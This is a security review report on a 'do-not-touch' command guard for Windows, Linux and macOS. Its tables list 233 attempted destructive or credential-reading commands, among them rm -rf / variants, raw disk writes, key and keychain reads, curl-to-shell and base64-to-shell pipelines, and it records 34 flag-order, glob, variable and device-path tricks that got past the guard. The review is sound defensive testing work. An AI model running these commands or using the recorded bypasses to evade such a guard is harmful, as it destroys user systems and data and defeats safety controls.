# Pass 110d — Independent security review of the do-not-touch guard

Date: 2026-12-27. Reviewer: independent reviewer (read-only).
No code or config was changed. This report is the only file written.

## Summary

The guard is a strong first line on paper: it validates its rule files, fails closed
when they are missing or unreadable, rejects owner `allow`/`exceptions` keys, unwraps
most shell wrappers, and blocks many dangerous Windows commands by category. Fail-closed
behaviour, the owner-file "additive only" promise, and the Settings card all passed.

It is **not safe against a determined bypass**. I ran **233 attempts** (67 Windows,
88 Linux, 78 macOS) directly through `DoNotTouchGuard.check_command` / `check_path`
with the OS name passed in, plus targeted probes. **34 attempts got through**:

| OS | Attempts | FAIL (allowed when it should block/warn) |
| --- | --- | --- |
| Windows | 67 | 11 |
| Linux | 88 | 16 |
| macOS | 78 | 7 |

The worst problem is the **POSIX `rm` command patterns**: `rm` flags are matched as an
exact ordered token list, wildcard path prefixes are skipped, and `cd`/variable
assignments are not carried into the next command. `cd /; rm -rf *` (Linux) and
`rm -fr /` (macOS) are allowed and delete the whole system. On Windows, the raw device
paths `\\.\PhysicalDrive0` and `\\.\HarddiskVolume3` are treated as relative file names
and allowed, so one write can destroy a disk. Script execution (`.bat`, `sh script.sh`,
`base64 | sh`) is also an open hole on every OS.

## How a decision is reached (code map)

### Windows engine — `scripts/do_not_touch.py`

- Rules are built from the defaults JSON at run time (`_load_definitions` L351,
  `_collect_locations` L381, `_build_rules` L476), using env values and Windows APIs;
  no drive letter is hard-coded. Missing/bad defaults add a `fail_closed_all` rule
  (`DEF-APP`), which matches every path (L1233) and every command (L1857).
- Path flow: `normalize_path` L907 → quote strip, `/`→`\`, `\\?\`/`\\.\`/UNC/volume
  prefix split (`_strip_windows_prefix`), env expansion (`%VAR%`, `!VAR!`, `$env:VAR`,
  `~`), unresolved variable → `DEF-EVASION`; trailing dot/space strip; reserved device
  names → `DEF-DEVICE`; ADS colon → `DEF-ADS`; `..` above root → `DEF-EVASION`;
  8.3 expansion; `os.path.realpath` for junctions/symlinks; then `_path_rule_matches`
  (case-insensitive, longest-prefix scoring, default beats owner).
- Command flow: `_normalise_command` → `_shell_hidden` (encoded/hidden text →
  `SHP-SHELL-HIDE`), unwrap `cmd /c`, `powershell -Command`, `Start-Process` (up to 6
  levels; bare `cmd`, `powershell -File`, encoded = refused), strip `^`/backtick
  escapes, expand env vars, split on `&`, `&&`, `||`, `|`, `;`, newline. Unresolved
  `%VAR%`/`$env:`/`!VAR!` → `SHP-SHELL-HIDE`. Then `_match_command_rules` L1660:
  category rules for format/disk/reg/service/power/ownership/boot/security/log/kill,
  recursive and wildcard delete rules, and path-argument checks via `check_path`
  (wildcard tokens are truncated to their literal prefix).
- No `eval`/backtick command substitution exists in cmd/PowerShell the same way as a
  POSIX shell; `$(...)` is not unwrapped, it is only seen as tokens.

### POSIX engine — `scripts/do_not_touch_posix.py`

- Rules: 128 shipped entries validated by `posix_validate_document`; `os: both` +
  `linux` or `macos` selected. Path globs compiled to regex (`*`=`[^/]*`,
  `**`=`.*`), `re.I` on macOS only. Precedence `BLOCK-ALL` > `BLOCK-CHANGE` > `WARN`,
  then longest literal, then default over owner (`_pick_best`).
- Path flow: `normalize_path` L359 → `$VAR`/`${VAR}`/`~` expansion (relative base from
  `base_dir`/`cwd`), `posixpath.normpath`, candidates = written path + Linux `/bin`→
  `/usr/bin`-style aliases or macOS `/etc`→`/private/etc` aliases + macOS
  `/System/Volumes/Data` strip + `os.path.realpath` when `os.name != "nt"`;
  `_inode_hits` compares device/inode. Fails closed (`DEF-EVASION`) on empty path,
  null byte, unresolved variable, unknown `~user`, or unexpandable home.
- Command flow: `_tokenize` (quotes, backslash, `$()`, backticks as nested subs), then
  `_parse_forms` L849 produces several "forms" per command: flat tokens, expanded flat,
  per-stage tokens, expanded stages, wrapper-unwrapped heads (`sudo`, `doas`, `su -c`,
  `env`, `timeout`, `xargs`, `nohup`/`nice`/`timeout`/etc., `busybox`, `sh`/`bash`/`-c`,
  `eval`, `find -exec`/`-delete`, `python -c`, `perl -e`, `osascript -e`). Command
  patterns match a form exactly token-for-token (`_tokens_match`) or as an ordered
  subsequence anchored on the first token (`_tokens_match_seq`, only when the pattern
  has no operators). Path-like pattern rules also run as path rules on path arguments
  (`_path_args` L1020); wildcard arguments are cut to their literal directory prefix.

### Refusal log and Settings

- Every refusal writes one append-only JSON line with the fields in the spec and calls
  `_redact` (`do_not_touch.py` L1950).
- `/api/computer/scope` (`website_service.py` L6223) returns `scope_state()` from
  `freedive_bridge.py` L287: defaults rows, owner state, errors, active-list label.
  It does **not** return refusal log rows. No other route serves the log.
- `website_settings.py` keeps both defaults files in `SKIP_FILES` (L30); `_split_id`
  (L804) accepts only files in `_files()` (which skips `SKIP_FILES`), so the Settings
  save path cannot write a defaults file. Owner values go through `validate_value`
  (L493+) and only add entries.

## Attempt results

Decision labels: BLOCK = blocked, WARN = confirmation required, ALLOW = passed.
PASS means blocked/warned correctly; FAIL means the destructive action would proceed.
Commands were traced through the guard functions with the OS name set explicitly; the
real host is Windows, so POSIX symlink/inode resolution branches did not execute (see
Not tested).

### Windows — 67 attempts, 11 FAIL

| # | Command / path | Decision | Rule | Result |
| --- | --- | --- | --- | --- |
| 1 | `del /s /q C:\Windows\System32` | BLOCK | DEF-SYS32 | PASS |
| 2 | `rd /s /q C:\Windows` | BLOCK | DEF-WIN | PASS |
| 3 | `cmd /c del C:\Windows\System32\kernel32.dll` | BLOCK | DEF-SYS32 | PASS |
| 4 | `powershell -Command "Remove-Item -Recurse -Force C:\Windows\System32"` | BLOCK | DEF-SYS32 | PASS |
| 5 | `Remove-Item -Recurse:$true -Force C:\Windows\System32` | BLOCK | DEF-SYS32 | PASS |
| 6 | `del C:\Windows\System32\kernel32.dll` | BLOCK | DEF-SYS32 | PASS |
| 7 | `rd /s /q C:\Windows\.` | BLOCK | DEF-WIN | PASS |
| 8 | `del /s /q C:\WINDOWS\SYSTEM32` | BLOCK | DEF-SYS32 | PASS |
| 9 | `del /s /q C:\Windows\System32\*.*` | BLOCK | DEF-SYS32 | PASS |
| 10 | `del C:\Windows\System32\..\..\Windows\System32\drivers\foo.sys` | BLOCK | DEF-DRIVERS | PASS |
| 11 | `format C:` | BLOCK | SHP-DISK-FORMAT | PASS |
| 12 | `diskpart` | BLOCK | SHP-DISK-FORMAT | PASS |
| 13 | `cipher /w:C:\\` | BLOCK | SHP-DISK-WIPE | PASS |
| 14 | `vssadmin delete shadows /all` | BLOCK | SHP-DISK-WIPE | PASS |
| 15 | `shutdown /s /t 0` | BLOCK | SHP-POWER | PASS |
| 16 | `reg delete HKLM\SAM /f` | BLOCK | SHP-REG-DEL | PASS |
| 17 | `reg add HKLM\Software\X /v Y /d Z` | BLOCK | SHP-REG-WRITE | PASS |
| 18 | `sc stop WinDefend` | BLOCK | SHP-SVC-STOP | PASS |
| 19 | `net stop WinDefend` | BLOCK | SHP-SVC-STOP | PASS |
| 20 | `Stop-Service WinDefend` | BLOCK | SHP-SVC-STOP | PASS |
| 21 | `takeown /f C:\Windows\System32 /r` | BLOCK | SHP-OWN | PASS |
| 22 | `icacls C:\Windows\System32 /grant Everyone:F /t` | BLOCK | SHP-OWN | PASS |
| 23 | `bcdedit /set {default} recoveryenabled No` | BLOCK | SHP-BOOT | PASS |
| 24 | `netsh advfirewall set allprofiles state off` | BLOCK | SHP-SEC-OFF | PASS |
| 25 | `wevtutil cl System` | BLOCK | SHP-LOG-CLR | PASS |
| 26 | `taskkill /f /im lsass.exe` | BLOCK | SHP-KILL-SYS | PASS |
| 27 | `taskkill /f /pid 500` | ALLOW | — | **FAIL** — fixed in 110e |
| 28 | `powershell -EncodedCommand SQBFAFgA` | BLOCK | SHP-SHELL-HIDE | PASS |
| 29 | `powershell -File C:\temp\x.ps1` | BLOCK | SHP-SHELL-HIDE | PASS |
| 30 | `echo x > C:\Windows\System32\evil.dll` | BLOCK | DEF-SYS32 | PASS |
| 31 | `echo x >C:\Windows\System32\evil.dll` | BLOCK | DEF-ADS | PASS |
| 32 | `copy C:\temp\evil.bin \\.\PhysicalDrive0` (cwd `C:\Users\Public`) | BLOCK | DEF-PROFILE | PASS (blocked only by cwd; see 57) |
| 33 | `echo x > \\?\GLOBALROOT\Device\HarddiskVolume3\Windows\System32\x` | BLOCK | DEF-GLOBALROOT | PASS |
| 34 | `del \\?\C:\Windows\System32\kernel32.dll` | BLOCK | DEF-SYS32 | PASS |
| 35 | `del C:\Users\Alice\Documents\report.docx` | BLOCK | DEF-USER-DATA | PASS |
| 36 | `del C:\Users\Alice\AppData\Local\x.txt` | BLOCK | DEF-APPDATA | PASS |
| 37 | `del "C:\Windows\System32\config\SAM"` | BLOCK | DEF-HIVES | PASS |
| 38 | `del C:\Wi*\System32\kernel32.dll` | BLOCK | SHP-DEL-WILD | PASS |
| 39 | `Set-ItemProperty HKLM:\...\Policies\System -Name EnableLUA -Value 0` | BLOCK | SHP-REG-WRITE | PASS |
| 40 | `Stop-Process -Name lsass` | ALLOW | — | **FAIL** — fixed in 110e |
| 41 | `cmd /c C:\Temp\cleanup.bat` | ALLOW | — | **FAIL** — fixed in 110e |
| 42 | `C:\Temp\cleanup.bat` | ALLOW | — | **FAIL** — fixed in 110e |
| 43 | `move C:\Windows\System32 C:\temp\sys32bak` | BLOCK | DEF-SYS32 | PASS |
| 44 | `robocopy C:\empty C:\Windows\System32 /mir` | BLOCK | DEF-SYS32 | PASS |
| 45 | `del C:\Windows\System32\config\SYSTEM` | BLOCK | DEF-HIVES | PASS |
| 46 | `Remove-Item -Recurse -Force $env:SystemRoot\System32` | BLOCK | DEF-SYS32 | PASS |
| 47 | `%SystemRoot%\System32\..\..\..\Windows\System32\cmd.exe /c rd /s /q C:\Windows` | BLOCK | DEF-WIN | PASS |
| 48 | `del D:\Boot\BCD` (this PC has only C:) | ALLOW | — | PASS (conditional; with D: present see 66) |
| 49 | `del C:\$Recycle.Bin\S-1-5-21-x` | BLOCK | DEF-RECYCLE | PASS |
| 50 | `echo x & del C:\Windows\System32\kernel32.dll` | BLOCK | DEF-SYS32 | PASS |
| 51 | `wmic logicaldisk get name` | ALLOW | — | PASS (safe) |
| 52 | path `C:\Windows\System32\config\SAM` | BLOCK | DEF-HIVES | PASS |
| 53 | path `\\.\PhysicalDrive0` (cwd `C:\Users\Public`) | BLOCK | DEF-PROFILE | PASS (cwd artifact; see 57) |
| 54 | path `\\.\GLOBALROOT\Device\HarddiskVolume3\Windows` | BLOCK | DEF-GLOBALROOT | PASS |
| 55 | path `C:\Users\Alice\Desktop\x.txt` | BLOCK | DEF-USER-DATA | PASS |
| 56 | path `C:\Users\Alice\project\main.py` | ALLOW | — | PASS (safe) |
| 57 | `copy x \\.\PhysicalDrive0` (cwd `C:\Temp`) | ALLOW | — | **FAIL** — fixed in 110e |
| 58 | `echo x > \\.\PhysicalDrive0` | ALLOW | — | **FAIL** — fixed in 110e |
| 59 | `echo x > \\.\HarddiskVolume3` | ALLOW | — | **FAIL** — fixed in 110e |
| 60 | `taskkill /f /im lsass` (no `.exe`) | ALLOW | — | **FAIL** — fixed in 110e |
| 61 | `Stop-Process -Name lsass` (probe repeat of 40) | ALLOW | — | **FAIL** — fixed in 110e |
| 62 | `Stop-Process -Id 500` | ALLOW | — | **FAIL** — fixed in 110e |
| 63 | `Remove-Item -Recurse -Force C:\Users\Alice\proj\build` | BLOCK | SHP-DEL-REC | PASS (false block, see below) |
| 64 | `del C:\Users\Alice\proj\*.tmp` | BLOCK | SHP-DEL-WILD | PASS (false block) |
| 65 | `del C:\Users\Alice\proj\tmp.txt` | ALLOW | — | PASS (safe) |
| 66 | `del D:\Boot\BCD` (drives `C:`, `D:` supplied) | BLOCK | DEF-BOOT | PASS |
| 67 | `del C:\Program Files\App\x.txt` (unquoted space) | ALLOW | — | **FAIL** — fixed in 110f (token split; see note) |

Note on 67: the Windows tokenizer splits on whitespace, so an unquoted path with a space
becomes two tokens and neither matches `DEF-PROGFILES`. cmd.exe and PowerShell mostly
require quotes for delete targets, which limits exploitability, but `Get-ChildItem
C:\Program Files` works unquoted and the path check is bypassed.

### Linux — 88 attempts, 16 FAIL

| # | Command | Decision | Rule | Result |
| --- | --- | --- | --- | --- |
| 1 | `rm -rf /` | BLOCK | SHR-02 | PASS |
| 2 | `rm -rf /*` | BLOCK | SHR-02 | PASS |
| 3 | `rm -fr /` | ALLOW | — | **FAIL** — fixed in 110e |
| 4 | `rm -r -f /` | ALLOW | — | **FAIL** — fixed in 110e |
| 5 | `rm -r -f --no-preserve-root /` | ALLOW | — | **FAIL** — fixed in 110e |
| 6 | `rm -rf --no-preserve-root /` | BLOCK | SHR-02 | PASS |
| 7 | `rm -rf -- /` | BLOCK | SHR-02 | PASS |
| 8 | `cd / && rm -rf *` | BLOCK | L-32 | PASS |
| 9 | `cd /; rm -rf *` | ALLOW | — | **FAIL** — fixed in 110e |
| 10 | `cd /etc && rm -rf *` | BLOCK | L-10 | PASS |
| 11 | `cd /et? && rm -rf *` | ALLOW | — | **FAIL** — fixed in 110e |
| 12 | `rm -rf /etc` | BLOCK | SHR-02 | PASS |
| 13 | `rm -rf /etc/` | BLOCK | L-10 | PASS |
| 14 | `rm -rf /et*/*` | ALLOW | — | **FAIL** — fixed in 110e |
| 15 | `rm -rf /etc/*` | BLOCK | L-10 | PASS |
| 16 | `rm -rf /etc/../etc/passwd` | BLOCK | L-15 | PASS |
| 17 | `rm -rf $DIR/*` | BLOCK | SHR-02 | PASS |
| 18 | `D=/etc; rm -rf "$D"` | ALLOW | — | **FAIL** — fixed in 110e |
| 19 | `D=/etc; rm -rf $D/passwd` | BLOCK | SHR-02 | PASS |
| 20 | `rm -rf ~/../..` | ALLOW | — | **FAIL** — fixed in 110e |
| 21 | `rm -rf ~` | BLOCK | SHR-02 | PASS |
| 22 | `sudo rm -rf /usr` | BLOCK | SHR-02 | PASS |
| 23 | `env rm -rf /etc` | BLOCK | SHR-02 | PASS |
| 24 | `nohup timeout 5 sh -c 'rm -rf /etc'` | BLOCK | SHR-02 | PASS |
| 25 | `bash -c "rm -rf /etc"` | BLOCK | SHR-02 | PASS |
| 26 | `eval "rm -rf /etc"` | BLOCK | SHR-02 | PASS |
| 27 | `busybox rm -rf /etc` | BLOCK | SHR-02 | PASS |
| 28 | `/bin/rm -rf /etc` | BLOCK | SHR-02 | PASS |
| 29 | `find / -delete` | BLOCK | SHR-02 | PASS |
| 30 | `find /etc -exec rm -rf {} \;` | BLOCK | L-10 | PASS |
| 31 | `find /etc \| xargs /bin/rm -f` | BLOCK | L-10 | PASS |
| 32 | `printf '/etc/passwd\0' \| xargs -0 /bin/rm -f` | BLOCK | L-10 | PASS |
| 33 | `sh /tmp/evil.sh` | ALLOW | — | **FAIL** — fixed in 110e |
| 34 | `cat ~/.ssh/id_rsa` | BLOCK | L-21 | PASS |
| 35 | `cp ~/.ssh/id_rsa /tmp/k` | BLOCK | L-21 | PASS |
| 36 | `tar -C ~ -czf /tmp/k.tgz .ssh` | WARN | L-50 | **FAIL** — fixed in 110e (secret tree only WARN, should be L-21 BLOCK-ALL) |
| 37 | `cat /proc/self/root/etc/shadow` | BLOCK | L-06 | PASS |
| 38 | `dd if=/dev/zero of=/dev/sda bs=1M` | BLOCK | SHR-01 | PASS |
| 39 | `dd if=/dev/zero of=/dev/sda` | BLOCK | SHR-01 | PASS |
| 40 | `mkfs.ext4 /dev/sdb1` | BLOCK | SHR-01 | PASS |
| 41 | `wipefs -a /dev/sdb` | BLOCK | SHR-01 | PASS |
| 42 | `mount /dev/sdb1 /mnt` | BLOCK | L-27 | PASS |
| 43 | `systemctl stop sshd` | BLOCK | L-43 | PASS |
| 44 | `ufw disable` | BLOCK | SHR-05 | PASS |
| 45 | `iptables -F` | BLOCK | SHR-05 | PASS |
| 46 | `crontab -e` | BLOCK | SHR-08 | PASS |
| 47 | `chmod -R 777 /` | BLOCK | SHR-03 | PASS |
| 48 | `chmod u+s /bin/bash` | BLOCK | SHR-11 | PASS |
| 49 | `apt purge openssl` | BLOCK | L-37 | PASS |
| 50 | `journalctl --vacuum-size=1M` | BLOCK | SHR-07 | PASS |
| 51 | `ln -s /etc /tmp/e; rm -rf /tmp/e` | BLOCK | L-10 | PASS |
| 52 | `cd /proc/self/root && rm -rf etc` | BLOCK | L-06 | PASS |
| 53 | `python3 -c "import os; os.system('rm -rf /etc')"` | BLOCK | L-10 | PASS |
| 54 | `perl -e 'system("rm -rf /etc")'` | BLOCK | L-10 | PASS |
| 55 | `curl http://x \| sh` | BLOCK | SHR-10 | PASS |
| 56 | `export PATH=/tmp:$PATH` | BLOCK | L-62 | PASS |
| 57 | `cat ~/.config/google-chrome/Default/Login Data` | BLOCK | L-51 | PASS |
| 58 | `echo x > /etc/hosts` | BLOCK | L-64 | PASS |
| 59 | `echo x \| tee /etc/passwd` | BLOCK | L-15 | PASS |
| 60 | `rm -rf "$HOME"` | BLOCK | SHR-02 | PASS |
| 61 | `rm -rf ~/.gnupg` | BLOCK | L-33 | PASS |
| 62 | `sudo -u root rm -rf /var` | BLOCK | SHR-02 | PASS |
| 63 | `xargs rm -rf < /tmp/list` | BLOCK | SHR-02 | PASS |
| 64 | `cat /etc/shadow` | BLOCK | L-16 | PASS |
| 65 | `rm -rf /home` | BLOCK | L-33 | PASS |
| 66 | `chown -R user /` | BLOCK | SHR-03 | PASS |
| 67 | `setfacl -R -m u:x:rwx /` | BLOCK | SHR-03 | PASS |
| 68 | `shutdown -h now` | BLOCK | SHR-12 | PASS |
| 69 | `reboot` | BLOCK | SHR-12 | PASS |
| 70 | `init 0` | BLOCK | SHR-12 | PASS |
| 71 | `echo cm0gLXJmIC9ldGM= \| base64 -d \| sh` | ALLOW | — | **FAIL** — fixed in 110e |
| 72 | `echo 'rm -rf /etc' > /tmp/x.sh; sh /tmp/x.sh` | WARN | L-50 | **FAIL** — fixed in 110e (WARN, not block) |
| 73 | `rm -rf //etc` | BLOCK | L-10 | PASS |
| 74 | `rm -rf /./etc` | BLOCK | L-10 | PASS |
| 75 | `rm -rf /home/alice/Documents` | BLOCK | L-33 | PASS |
| 76 | `PATH=/tmp:$PATH rm -rf /etc` | BLOCK | SHR-02 | PASS |
| 77 | `vmware-toolbox-cmd` | ALLOW | — | PASS (safe) |
| 78 | `echo hi > /usr/bin/x` | BLOCK | L-08 | PASS |
| 79 | `rm -rf /etc && echo done` | BLOCK | SHR-02 | PASS |
| 80 | `rm -rf $(echo /etc)` | BLOCK | SHR-02 | PASS |
| 81 | `` `echo rm` -rf /etc `` | BLOCK | SHR-02/L-10 | PASS |
| 82 | `rm -rf /et*/` | ALLOW | — | **FAIL** — fixed in 110e |
| 83 | `rm -rf /var/l?g` | ALLOW | — | **FAIL** — fixed in 110e |
| 84 | `rm -R -f /etc` | BLOCK | L-10 | PASS |
| 85 | `rm --recursive --force /etc` | BLOCK | L-10 | PASS |
| 86 | `cd / ; rm -rf *` | ALLOW | — | **FAIL** — fixed in 110e |
| 87 | `X=/etc; rm -rf $X` | ALLOW | — | **FAIL** — fixed in 110e |
| 88 | `crontab -l` | BLOCK | L-46 | PASS (false block) |

Notes: 19 was blocked only because the unset `$D` left `/passwd`, which matched
`rm -rf /*`; the shell would really substitute `/etc/passwd`. 84/85 show that when a
protected path is written with a literal `/etc`, the path-argument check saves the day
regardless of flags; only `/` and glob paths bypass that check. 11 `cd /et?` works
because the glob prefix `/et` collapses to `/` and `_path_args` skips it.

### macOS — 78 attempts, 7 FAIL

| # | Command / path | Decision | Rule | Result |
| --- | --- | --- | --- | --- |
| 1 | `rm -fr /` | ALLOW | — | **FAIL** — fixed in 110e |
| 2 | `rm -r -f /` | ALLOW | — | **FAIL** — fixed in 110e |
| 3 | `rm -rf ~/../..` | ALLOW | — | **FAIL** — fixed in 110e |
| 4 | `cd /; rm -rf *` | ALLOW | — | **FAIL** — fixed in 110e |
| 5 | `cd /et?; rm -rf *` | ALLOW | — | **FAIL** — fixed in 110e |
| 6 | `rm -rf /System/Library` | BLOCK | M-01 | PASS |
| 7 | `rm -rf /System/Volumes/Data/usr` | BLOCK | M-03 | PASS |
| 8 | `rm -rf /SYSTEM/LIBRARY` | BLOCK | M-01 | PASS (case-insensitive) |
| 9 | `rm -rf /private/etc` | BLOCK | M-04 | PASS |
| 10 | `rm -rf /etc` | BLOCK | SHR-02 | PASS |
| 11 | `rm -rf /tmp/x` | BLOCK | M-05 | PASS |
| 12 | `rm -rf /Users` | BLOCK | M-46 | PASS |
| 13 | `rm -rf /Users/alice` | BLOCK | SHR-02 | PASS |
| 14 | `rm -rf /Applications` | BLOCK | SHR-02 | PASS |
| 15 | `diskutil eraseDisk APFS x disk2` | BLOCK | SHR-01 | PASS |
| 16 | `diskutil apfs deleteVolume disk3` | BLOCK | M-33 | PASS |
| 17 | `csrutil disable` | BLOCK | M-10 | PASS |
| 18 | `fdesetup disable` | BLOCK | M-36 | PASS |
| 19 | `nvram -d boot-args` | BLOCK | SHR-12 | PASS |
| 20 | `tmutil disable` | BLOCK | M-29 | PASS |
| 21 | `spctl --master-disable` | BLOCK | M-38 | PASS |
| 22 | `xattr -d com.apple.quarantine /Applications/x.app` | BLOCK | M-41 | PASS |
| 23 | `defaults write com.apple.finder X Y` | BLOCK | M-16 | PASS |
| 24 | `pmset -a sleep 0` | BLOCK | M-17 | PASS |
| 25 | `killall -9 WindowServer` | BLOCK | M-15 | PASS |
| 26 | `osascript -e 'tell application "System Events" to shut down'` | BLOCK | M-18 | PASS |
| 27 | `brew uninstall x` | BLOCK | M-42 | PASS |
| 28 | `mount -uw /` | BLOCK | M-02 | PASS |
| 29 | `launchctl bootout system/x` | BLOCK | SHR-04 | PASS |
| 30 | `socketfilterfw --setglobalstate off` | BLOCK | SHR-05 | PASS |
| 31 | `security dump-keychain` | BLOCK | SHR-09 | PASS |
| 32 | `security find-generic-password -ga` | BLOCK | SHR-09 | PASS |
| 33 | `cat ~/Library/Keychains/login.keychain-db` | BLOCK | M-26 | PASS |
| 34 | `cat ~/.aws/credentials` | BLOCK | M-27 | PASS |
| 35 | `cat ~/.ssh/id_rsa` | BLOCK | M-27 | PASS |
| 36 | `tar -C ~ -czf /tmp/k.tgz .ssh` | BLOCK | M-05 | PASS (blocked by /tmp output path) |
| 37 | `sudo rm -rf /` | BLOCK | SHR-02 | PASS |
| 38 | `env rm -rf /System` | BLOCK | SHR-02 | PASS |
| 39 | `bash -c 'rm -rf /Library'` | BLOCK | SHR-02 | PASS |
| 40 | `sh -c 'rm -rf /'` | BLOCK | SHR-02 | PASS |
| 41 | `busybox rm -rf /etc` | BLOCK | SHR-02 | PASS |
| 42 | `/bin/rm -rf /etc` | BLOCK | SHR-02 | PASS |
| 43 | `/bin/rm -fr /` | ALLOW | — | **FAIL** — fixed in 110e |
| 44 | `find / -delete` | BLOCK | SHR-02 | PASS |
| 45 | `find /System -exec rm -rf {} \;` | BLOCK | M-01 | PASS |
| 46 | `D=/System; rm -rf "$D"` | ALLOW | — | **FAIL** — fixed in 110e |
| 47 | `echo x > /etc/hosts` | BLOCK | M-04 | PASS |
| 48 | `ln -s /System /tmp/s; rm -rf /tmp/s` | BLOCK | M-05 | PASS |
| 49 | `sh /tmp/e.sh` | BLOCK | M-05 | PASS |
| 50 | `python3 -c "import shutil; shutil.rmtree('/System/Library')"` | BLOCK | M-01 | PASS |
| 51 | `sudo -u root rm -rf /Users` | BLOCK | M-46 | PASS |
| 52 | `rm -rf ~/Library/Application Support` | BLOCK | M-19 | PASS |
| 53 | `cat /var/root/.ssh/id_rsa` | BLOCK | M-04 | PASS |
| 54 | `rm -rf /Library` | BLOCK | SHR-02 | PASS |
| 55 | `rm -rf /opt/homebrew` | BLOCK | M-42 | PASS |
| 56 | `rm -rf /bin` | BLOCK | SHR-02 | PASS |
| 57 | `rm -rf /System/Volumes/Data/System/Library` | BLOCK | M-03 | PASS |
| 58 | `rm -rf /System/Volumes/Data/etc` | BLOCK | M-03 | PASS |
| 59 | `rm -rf /System/../etc` | BLOCK | M-04 | PASS |
| 60 | `rm -rf /private/etc/../System/Library` | ALLOW | — | PASS (normalises to `/private/System/Library`, which does not exist) |
| 61 | `cat ~/Library/Application Support/com.apple.TCC/TCC.db` | BLOCK | M-19 | PASS |
| 62 | `sqlite3 ~/Library/Application Support/com.apple.TCC/TCC.db 'select...'` | BLOCK | M-19 | PASS |
| 63 | `systemsetup -setremotelogin on` | BLOCK | M-49 | PASS |
| 64 | `networksetup -setdnsservers Wi-Fi 8.8.8.8` | BLOCK | M-49 | PASS |
| 65 | `xcode-select --switch /tmp/x` | BLOCK | M-44 | PASS |
| 66 | `port uninstall x` | BLOCK | M-43 | PASS |
| 67 | `sfltool reset` | BLOCK | M-51 | PASS |
| 68 | `rm -rf /Users/Shared/x` | BLOCK | M-19 | PASS |
| 69 | `cat /etc/passwd` | BLOCK | M-04 | PASS |
| 70 | `rm -rf /var/db` | BLOCK | M-04 | PASS |
| 71 | `ls /Applications` | WARN | M-08 | PASS (false block) |
| 72 | `defaults read com.apple.finder` | ALLOW | — | PASS (safe) |
| 73 | `security list-keychains` | ALLOW | — | PASS (safe) |
| 74 | `brew list` | ALLOW | — | PASS (safe) |
| 75 | `pmset -g` | ALLOW | — | PASS (safe) |
| 76 | `/usr/bin/git status` | ALLOW | — | PASS (safe) |
| 77 | `rm -rf /Users/alice/proj/node_modules` | BLOCK | M-19 | PASS (false block) |
| 78 | `rm /Users/alice/proj/tmp.txt` | BLOCK | M-19 | PASS (false block) |

Note: 43 is the same defect as Linux 3 (`rm -fr /`), showing the macOS pattern list
`M-45` is exact-match only. The only thing that saves `/Applications` (14) or `/Library`
(54) is the `rm -rf /...` string pattern; with `-fr` or a leading `cd`, nothing matches.

## Ordered fix list

| # | Severity | Fix |
| --- | --- | --- |
| 1 | Critical | POSIX `rm` matching must be flag-order independent and must evaluate the final operand set. Normalise short flag clusters (`-fr` = `-r -f`, accept `-r`, `-R`, `--recursive`, `--force`, `--no-preserve-root` in any order, skip `--`), and block when any operand normalises to `/` or to a direct child of `/` under a recursive/force delete. Fix `_path_args` so a wildcard in the first segment does not collapse to `/` and skip the check: expand a glob prefix by its parent directory (`/et*/` → check `/` and refuse a recursive delete that can expand to root-level system dirs), and block `rm` of `/var/l?g`/`/et*/` style globs whose pattern matches a protected path. Treat `cd X; ...` as carrying the directory into later stages (or refuse a `cd` to a protected path or to `/` combined with a delete). Add regression tests for attempts 3,4,5,9,11,14,20,82,83,86 and macOS 1-5,43. |
| 2 | Critical | POSIX variable assignments (`D=/etc; rm -rf "$D"`) and shell state are not tracked. Either resolve simple `NAME=value` assignments in `_parse_forms`/`_expand_tokens` for the remainder of the command, or fail closed (`DEF-EVASION`/`SHP-SHELL-HIDE`-style) when a command both assigns/overrides a variable and performs a destructive verb, and when an expanded variable yields an empty path that disappears from the operands (so `"$D"` cannot silently become no argument). Same for `~` + `..` escaping home: normalise `~/../..` to `/` and block recursive delete of `/`. Add tests for attempts 18,20,87 and macOS 3,46. |
| 3 | Critical | Windows `\\.\` device paths: `_strip_windows_prefix` turns `\\.\PhysicalDrive0` and `\\.\HarddiskVolume3` into a "local" relative name, which then joins the cwd and passes. Deny every `\\.\` path whose remainder is not a drive letter root (block `PhysicalDrive`, `HarddiskVolume`, `CdRom`, etc.) with `DEF-GLOBALROOT`/`DEF-DEVICE`, in both `normalize_path` and command path checks. Add tests for attempts 57-59 and `check_path(r"\\.\PhysicalDrive0")`. |
| 4 | High | Script execution is not inspected on any OS. `cmd /c C:\Temp\x.bat`, `C:\Temp\x.bat`, `sh /tmp/e.sh`, `echo 'rm ...' > x.sh; sh x.sh` (WARN only on Linux) and `base64 -d \| sh` pass. Either refuse to run script files (`.bat`, `.cmd`, `.ps1`, `.sh`, `.py`, and any `sh script`/`cmd /c script` target) unless the file content is also checked, or read the target script and recursively run `check_command` on its lines. Also block `base64 -d \| sh` / decode-to-shell pipelines. Add tests. |
| 5 | High | `tar -C ~ ... .ssh` on Linux only WARNs (`L-50`) instead of `L-21` BLOCK-ALL. Resolve relative command arguments against `-C`/cwd and evaluate bare hidden names (`.ssh`, `.gnupg`, `.aws`, `Library/Keychains`) as path arguments. |
| 6 | High | Windows process kills: `CORE_PROCESSES` stores names with `.exe`, so `taskkill /f /im lsass`, `Stop-Process -Name lsass` pass; kill by PID (`taskkill /f /pid`, `Stop-Process -Id`) is never checked. Normalise names with `.exe`, and refuse or require confirmation for force-killing a core PID (resolve PID to name when possible, fail closed when not). Add tests for attempts 27,40,60,61,62. |
| 7 | Medium | Windows whitespace tokenizer splits unquoted paths with spaces (`del C:\Program Files\App\x.txt` → ALLOW). Rejoin tokens that form a protected prefix (for example when a token equals a protected root's first word), or reject unquoted paths containing protected prefixes. (fixed in 110f). |
| 8 | Medium | Refusal log `_redact` leaks secrets in common forms: URLs with `user:pass@`, `-pSecret`, `AWS_SECRET_ACCESS_KEY=...`, `https://token@github.com`. Add redaction for `scheme://userinfo@`, `-p<value>`/`--password=<value>` (any spelling), `*_KEY=`, `*_TOKEN=`, `*_SECRET=` and bearer/authorization headers. (fixed in 110f). |
| 9 | Medium | Windows owner `folders` and `pathPatterns` entries are stored in `owner_rules` but `check_path`/`_path_rule_matches` only iterate `self.rules`, so an owner folder rule never blocks a file (`C:\Data\Custom\f.txt` ALLOW with owner `folders:["Custom"]`). Append owner folder/pattern rules into the path matching list (as POSIX does), or evaluate `owner_rules` in `check_path`. (fixed in 110f). |
| 10 | Low | `detect_guard_os` falls back to the host OS for any unknown name, and to Linux on unknown POSIX hosts (for example FreeBSD). That silently applies a rule set that was not designed for the host. Fail closed (`DEF-APP` with a clear "unsupported OS" message) when the platform is not Windows, macOS or Linux, and log/report an unknown explicit `os_name`. (fixed in 110f). |
